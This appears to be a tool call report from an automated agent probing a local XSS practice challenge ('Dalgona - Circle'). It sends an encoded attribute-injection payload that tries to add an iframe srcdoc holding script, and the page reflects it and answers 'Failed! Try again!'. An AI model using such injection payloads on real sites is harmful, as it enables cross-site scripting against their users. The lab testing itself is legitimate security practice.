# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: srcdoc_pct26_encode_test
- **Call ID**: 3KlCKUUEKFvNSGvJd65fZEfuc9H

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=" srcdoc="%26lt%3Bscript%26gt%3Balert('XSS')%26lt%3B/script%26gt%3B
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32832/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32832/page)
[info] request packet (278 bytes):
GET /page?url=%22+srcdoc%3D%22%2526lt%253Bscript%2526gt%253Balert%28%27XSS%27%29%2526lt%253B%2Fscript%2526gt%253B HTTP/1.1
Host: 127.0.0.1:32832
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32832 is open
[info] dns: 101ns, connect: 176.143µs, server: 183.076053ms, total: 184.639177ms
[info] response: HTTP/1.0 200 OK (body size: 1012)
[info] request packet [size:278] saved to /home/djx/yakit-projects/temp/http-request-4088892418.txt
[info] response packet [size:1168] saved to /home/djx/yakit-projects/temp/http-response-957496108.txt
[info] response packet (1168 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 03:51:43 GMT
Content-Length: 1012


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss2.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">

                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=url placeholder="Enter the URL you want to visit...">
                    <iframe src=" srcdoc=%26lt%3Bscript%26gt%3Balert('XSS')%26lt%3B/script%26gt%3B"></iframe>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
